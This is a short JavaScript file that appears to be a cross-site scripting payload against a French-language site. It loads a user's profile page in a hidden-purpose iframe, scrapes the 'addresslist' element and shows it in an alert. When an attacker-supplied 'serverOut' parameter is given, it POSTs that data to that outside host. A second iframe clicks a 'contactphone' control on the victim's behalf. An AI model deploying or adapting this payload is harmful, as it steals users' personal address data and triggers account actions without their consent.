const q = new URLSearchParams(location.search);
const pathExtract = q.get('pathExtract') ?? '/fr/fr/profil/';
const extractClass = q.get('extract') ?? 'addresslist';
const pathClick = q.get('pathClick') ?? '/fr/fr/profil/';
const clickOnName = q.get('clickon') ?? 'contactphone';
const serverout = q.get('serverOut') ?? '';

function extract() {
    var ifrmExtract = document.createElement('iframe');
    ifrmExtract.setAttribute('src', pathExtract);
    ifrmExtract.style.width = '800px';
    ifrmExtract.style.height = '800px';
    ifrmExtract.id = 'extractFrame';
    document.body.appendChild(ifrmExtract);

    ifrmExtract.onload = function () {
        setTimeout(function () {
            var contentWindow = ifrmExtract.contentWindow;
            var data = contentWindow.document.getElementsByClassName(extractClass)[0]?.outerHTML || '';
            alert(data);
            if (serverout) {
                fetch(serverout, { method: 'POST', mode: 'no-cors', keepalive: true,
                    body: JSON.stringify({ from: location.href, path: pathExtract, extract: extractClass, data: data }) });
            }
        }, 2000);
    };
}

function clicked() {
    var ifrmClick = document.createElement('iframe');
    ifrmClick.setAttribute('src', pathClick);
    ifrmClick.style.width = '800px';
    ifrmClick.style.height = '800px';
    ifrmClick.id = 'clickFrame';
    document.body.appendChild(ifrmClick);

    ifrmClick.onload = function () {
        setTimeout(function () {
            var contentWindow = ifrmClick.contentWindow;
            contentWindow.document.getElementsByName(clickOnName)[0]?.click();
            console.log(contentWindow.document?.getElementsByName(clickOnName)[0]?.outerHTML + ' clicked');
        }, 1000);
    };
}

clicked();
extract();
